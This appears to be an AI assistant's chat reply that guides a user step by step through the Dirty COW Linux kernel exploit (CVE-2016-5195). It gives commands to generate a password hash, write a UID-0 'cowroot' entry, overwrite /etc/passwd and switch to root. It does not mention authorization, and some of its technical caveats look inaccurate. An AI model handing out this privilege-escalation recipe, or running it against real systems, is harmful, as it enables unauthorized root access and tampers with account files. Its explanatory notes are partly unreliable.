 **Dirty COW exploit**  (`CVE-2016-5195`) — a classic local privilege escalation vulnerability in Linux.

The error you're getting:



```makefile
usage: dirtyc0w target_file new_content
```


Means the exploit expects:

 
- `target_file`: a file you don’t have write access to (like `/etc/passwd`)
 
- `new_content`: a file that contains what you want to overwrite it with



---



## 🚀 Goal: Use Dirty COW to Get Root 

We'll overwrite `/etc/passwd` to add a new root user.


---



## 🛠️ Step-by-Step Dirty COW Root Exploit 



---


✅ Step 1: Prepare a Fake `/etc/passwd` Line

Generate a password hash:



```bash
openssl passwd -1 -salt cowroot password123
```


Example output:



```swift
$1$cowroot$3nhH5WmctXl20nWxKKn8C/
```

Now create a file called `cowroot.txt`:


```bash
echo 'cowroot:$1$cowroot$3nhH5WmctXl20nWxKKn8C/:0:0:pwned:/root:/bin/bash' > cowroot.txt
```



---



### ✅ Step 2: Run Dirty COW 

Use the exploit to overwrite `/etc/passwd`:


```bash
./dirtyc0w /etc/passwd cowroot.txt
```

If successful, your new root user `cowroot` is now in `/etc/passwd`.


---



### ✅ Step 3: Switch to Root User 


Now use the new user:



```bash
su cowroot
```


Password:



```nginx
password123
```

🔥 **Boom — you’re root.** 


---



## ⚠️ Notes 

 
- This works only if:

 
  - Kernel is vulnerable (you can check with `uname -r`)
 
  - `/etc/passwd` is not mounted as read-only
 
- Dirty COW only overwrites **memory-backed files**  (not ones with `nosuid` or special mount options)



---



## 🧠 Not Working? 


Let me know:

 
- What exploit version you're using
 
- Kernel version (`uname -r`)
 
- Any errors during overwrite
